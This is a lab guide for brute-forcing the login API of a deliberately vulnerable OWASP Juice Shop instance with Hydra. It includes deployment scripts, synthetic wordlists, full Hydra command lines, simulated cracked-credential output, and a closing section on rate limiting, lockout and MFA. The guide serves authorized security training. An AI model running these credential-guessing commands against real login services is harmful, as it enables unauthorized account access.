# Hydra – OWASP Juice Shop Authentication Security Lab
### Two-VM Practical Training Guide (Amazon Linux 2023)

> **Scope & Authorization Notice**
> This lab is for **authorized, isolated training environments only**. Hydra must only be pointed at VM1's OWASP Juice Shop instance, which is a purpose-built vulnerable training application. Do not run Hydra against any system you do not own or have explicit written permission to test. Place both VMs in a private subnet / security group that blocks public internet access.

---

## Lab Topology

| VM | Role | OS | Storage | Port |
|---|---|---|---|---|
| VM 1 | OWASP Juice Shop Server | Amazon Linux 2023 | 8 GB | 3000 |
| VM 2 | Hydra Training Machine | Amazon Linux 2023 | 8 GB | — |

Security Group Rule: Allow TCP 3000 **only** from VM 2's private IP and the trainer's IP.

---

# PART 1 — VM 1: OWASP Juice Shop Server

## 1.1 Docker Installation & Juice Shop Deployment Script

Save as `setup_vm1.sh` on VM 1 and run:

```bash
chmod +x setup_vm1.sh
sudo bash setup_vm1.sh
```

```bash
#!/bin/bash
# =========================================================
# VM1 - OWASP Juice Shop Deployment Script
# Amazon Linux 2023 | Docker | Port 3000
# Safe to re-run: removes any previous Juice Shop container
# before deploying a fresh one.
# =========================================================
set -e

echo "[0/5] Cleaning up any previous Juice Shop container..."
sudo docker stop juice-shop 2>/dev/null || true
sudo docker rm juice-shop 2>/dev/null || true

echo "[1/5] Updating system packages..."
sudo dnf update -y

echo "[2/5] Installing Docker..."
sudo dnf install -y docker

echo "[3/5] Starting and enabling Docker..."
sudo systemctl enable docker
sudo systemctl start docker
sudo usermod -aG docker ec2-user

echo "[4/5] Pulling and running the OWASP Juice Shop container..."
sudo docker pull bkimminich/juice-shop
sudo docker run -d \
  --name juice-shop \
  --restart unless-stopped \
  -p 3000:3000 \
  bkimminich/juice-shop

echo "[5/5] Waiting for the application to start..."
sleep 8

PRIVATE_IP=$(hostname -I | awk '{print $1}')
echo "=========================================================="
echo "Deployment complete."
echo "OWASP Juice Shop URL: http://${PRIVATE_IP}:3000"
echo "=========================================================="
```

## 1.2 Automatic URL Display

The script prints the access URL automatically at the end of deployment using the VM's private IP:

```
OWASP Juice Shop URL: http://172.31.x.x:3000
```

---

## 1.3 Container Verification

**Topic Name:** Check Running Containers
**Command**
```bash
sudo docker ps
```
**Purpose:** Confirm the Juice Shop container is running.
**Expected Output:**
```
CONTAINER ID   IMAGE                 STATUS         PORTS                    NAMES
3f2a9b1c7d44   bkimminich/juice-shop Up 2 minutes   0.0.0.0:3000->3000/tcp  juice-shop
```

---

**Topic Name:** View Container Logs
**Command**
```bash
sudo docker logs juice-shop --tail 20
```
**Purpose:** Verify the application started without errors.
**Expected Output:**
```
info: Server listening on port 3000
```

---

## 1.4 Website Connectivity Check

**Topic Name:** Test HTTP Connectivity
**Command**
```bash
curl -I http://localhost:3000
```
**Purpose:** Confirm the web server responds on port 3000.
**Expected Output:**
```
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
```

---

## 1.5 Create a Test Account for the Exercise

Juice Shop allows self-registration. For this lab, create one **deliberately weak** test account so Hydra has a known, lab-controlled target. Do this once through the website UI or with `curl`:

**Topic Name:** Register Lab Test Account
**Command**
```bash
curl -s -X POST http://localhost:3000/api/Users/ \
  -H "Content-Type: application/json" \
  -d '{"email":"student1@juice-sh.op","password":"Summer2024!","passwordRepeat":"Summer2024!"}'
```
**Purpose:** Create a known weak-password account used later by Hydra for the demonstration, instead of targeting real Juice Shop challenge accounts.
**Expected Output:**
```
{"status":"success","data":{"email":"student1@juice-sh.op", ...}}
```

> Trainers can repeat this with a few different emails/passwords per student group — just add the matching values into the Hydra wordlists in Part 2.

---

## 1.6 Access Restriction

* Keep the Juice Shop container reachable **only** from VM 2 and the trainer's management IP (enforce via security group, not just application logic).
* Do not expose port 3000 to the public internet at any point during training.
* Reset or redeploy the container (`setup_vm1.sh`) between batches so no leftover test accounts persist.

---

# PART 2 — VM 2: Hydra Training Machine

Format for every topic below: **Topic → Command → Purpose → Expected Output**

## 2.1 Hydra Installation (Build from Source)

Hydra is not in the default Amazon Linux 2023 repositories, so it is built from source.

**Command**
```bash
sudo dnf groupinstall -y "Development Tools" && sudo dnf install -y gcc make git openssl-devel libssh-devel ncurses-devel pcre-devel gtk3-devel && git clone https://github.com/vanhauser-thc/thc-hydra.git && cd thc-hydra && ./configure && make && sudo make install
```
**Purpose:** Install all build dependencies, then compile and install Hydra.
**Expected Output:**
```
make[1]: Leaving directory '/home/ec2-user/thc-hydra'
Installation complete.
```

---

## 2.2 Verify Hydra Installation

**Command**
```bash
hydra -h | head -5
```
**Purpose:** Confirm Hydra is installed and runnable.
**Expected Output:**
```
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - for legal purposes only
Syntax: hydra [[[-l LOGIN|-L FILE] [-p PASS|-P FILE]] | [-C FILE]] ...
```

---

## 2.3 Create Synthetic Classroom Wordlists

**Command**
```bash
mkdir -p ~/wordlists && printf "student1@juice-sh.op\nstudent2@juice-sh.op\nstudent3@juice-sh.op\nadmin@juice-sh.op\n" > ~/wordlists/usernames.txt && printf "password1\nwelcome2024\nSummer2024!\nQwerty123\nTest@123\n" > ~/wordlists/passwords.txt
```
**Purpose:** Build small, fictional username and password lists for classroom use (no real or production credentials).
**Expected Output:**
```
~/wordlists/usernames.txt and ~/wordlists/passwords.txt created
```

**Topic Name:** View the Wordlists
**Command**
```bash
cat ~/wordlists/usernames.txt ~/wordlists/passwords.txt
```
**Purpose:** Confirm wordlist contents before running Hydra.
**Expected Output:**
```
student1@juice-sh.op
student2@juice-sh.op
student3@juice-sh.op
admin@juice-sh.op
password1
welcome2024
Summer2024!
Qwerty123
Test@123
```

---

## 2.4 Hydra Command-Line Options Overview

| Option | Meaning |
|---|---|
| `-l` | Single login name |
| `-L` | File containing list of login names |
| `-p` | Single password |
| `-P` | File containing list of passwords |
| `-t` | Number of parallel tasks (threads) |
| `-f` | Stop after first valid login/password pair is found |
| `-o` | Save found results to an output file |
| `-V` | Verbose mode — show each login attempt |
| `-s` | Specify a non-default port |

---

## 2.5 Username Wordlist Option

**Command**
```bash
hydra -L ~/wordlists/usernames.txt -p Test@123 <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json" -V
```
**Purpose:** Test one known password against a list of usernames.
**Expected Output (simulated):**
```
[ATTEMPT] target 172.31.x.x - login "student1@juice-sh.op" - pass "Test@123"
[ATTEMPT] target 172.31.x.x - login "admin@juice-sh.op" - pass "Test@123"
```

---

## 2.6 Password Wordlist Option

**Command**
```bash
hydra -l student1@juice-sh.op -P ~/wordlists/passwords.txt <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json" -V
```
**Purpose:** Test one known username against a list of passwords.
**Expected Output (simulated):**
```
[ATTEMPT] target 172.31.x.x - login "student1@juice-sh.op" - pass "password1"
[ATTEMPT] target 172.31.x.x - login "student1@juice-sh.op" - pass "welcome2024"
[ATTEMPT] target 172.31.x.x - login "student1@juice-sh.op" - pass "Summer2024!"
```

---

## 2.7 HTTP POST Authentication Testing (Full Combination)

**Command**
```bash
hydra -L ~/wordlists/usernames.txt -P ~/wordlists/passwords.txt <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json"
```
**Purpose:** Test every username against every password using Juice Shop's login API endpoint.
**Expected Output (simulated):**
```
Hydra v9.5 starting at 2026-12-11
[DATA] attacking http-post-form://172.31.x.x:3000/rest/user/login
[3000][http-post-form] host: 172.31.x.x   login: student1@juice-sh.op   password: Summer2024!
1 of 1 target successfully completed, 1 valid password found
```

> The matched pair (`student1@juice-sh.op` / `Summer2024!`) is the account the trainer created in Part 1, Section 1.5 — fully synthetic and lab-controlled.

---

## 2.8 Parallel Tasks Option

**Command**
```bash
hydra -L ~/wordlists/usernames.txt -P ~/wordlists/passwords.txt -t 4 <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json"
```
**Purpose:** Run 4 login attempts in parallel to speed up testing.
**Expected Output (simulated):**
```
[DATA] max 4 tasks per 1 server, overall 4 tasks
[3000][http-post-form] host: 172.31.x.x   login: student1@juice-sh.op   password: Summer2024!
```

---

## 2.9 Stop-on-Success Condition

**Command**
```bash
hydra -L ~/wordlists/usernames.txt -P ~/wordlists/passwords.txt -f <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json"
```
**Purpose:** Stop the entire attack as soon as one valid login/password pair is found, instead of testing all remaining combinations.
**Expected Output (simulated):**
```
[3000][http-post-form] host: 172.31.x.x   login: student1@juice-sh.op   password: Summer2024!
1 of 1 target successfully completed, 1 valid password found
Hydra finished at 2026-12-11 (stopped on first success)
```

---

## 2.10 Output File Option

**Command**
```bash
hydra -L ~/wordlists/usernames.txt -P ~/wordlists/passwords.txt -o ~/hydra_results.txt <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json"
```
**Purpose:** Save discovered valid login pairs to a file for reporting.
**Expected Output:**
```
[3000][http-post-form] host: 172.31.x.x   login: student1@juice-sh.op   password: Summer2024!
Results saved to ~/hydra_results.txt
```

---

## 2.11 Display Saved Results

**Command**
```bash
cat ~/hydra_results.txt
```
**Purpose:** View previously saved Hydra findings.
**Expected Output:**
```
[3000][http-post-form] host: 172.31.x.x   login: student1@juice-sh.op   password: Summer2024!
```

---

## 2.12 Authentication Protection, Rate Limiting & Lockout Testing

| Topic Name | Technique | Purpose | Expected Result |
|---|---|---|---|
| Rate Limiting | Limit login attempts per IP per minute (e.g., Nginx `limit_req`, AWS WAF rate rule) | Slows down automated guessing | Hydra attempts start returning HTTP 429 after threshold |
| Account Lockout | Lock account after N failed attempts (e.g., 5) for a cooldown period | Stops further guessing on that account | Login attempts return "account locked" message even with correct password |
| CAPTCHA | Require CAPTCHA after repeated failures | Blocks fully automated tools like Hydra | Hydra attempts fail to parse CAPTCHA, attack stops progressing |
| Multi-Factor Authentication (MFA) | Require OTP/second factor after password check | Password alone is no longer enough to log in | Hydra may find the password but cannot complete login |
| Strong Password Policy | Enforce minimum length/complexity at registration | Reduces chance of weak passwords in the wordlist matching | Fewer or no matches found during the wordlist attack |

**Topic Name:** Test Lockout Behavior
**Command**
```bash
hydra -l student1@juice-sh.op -P ~/wordlists/passwords.txt <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json" -V
```
**Purpose:** Demonstrate what students should see once lockout protection is enabled on the target app.
**Expected Output (simulated, with lockout enabled):**
```
[ATTEMPT] login "student1@juice-sh.op" - pass "password1" ... failed
[ATTEMPT] login "student1@juice-sh.op" - pass "welcome2024" ... failed
[ATTEMPT] login "student1@juice-sh.op" - pass "Summer2024!" ... account locked, try again later
0 valid passwords found (account locked after 3 attempts)
```

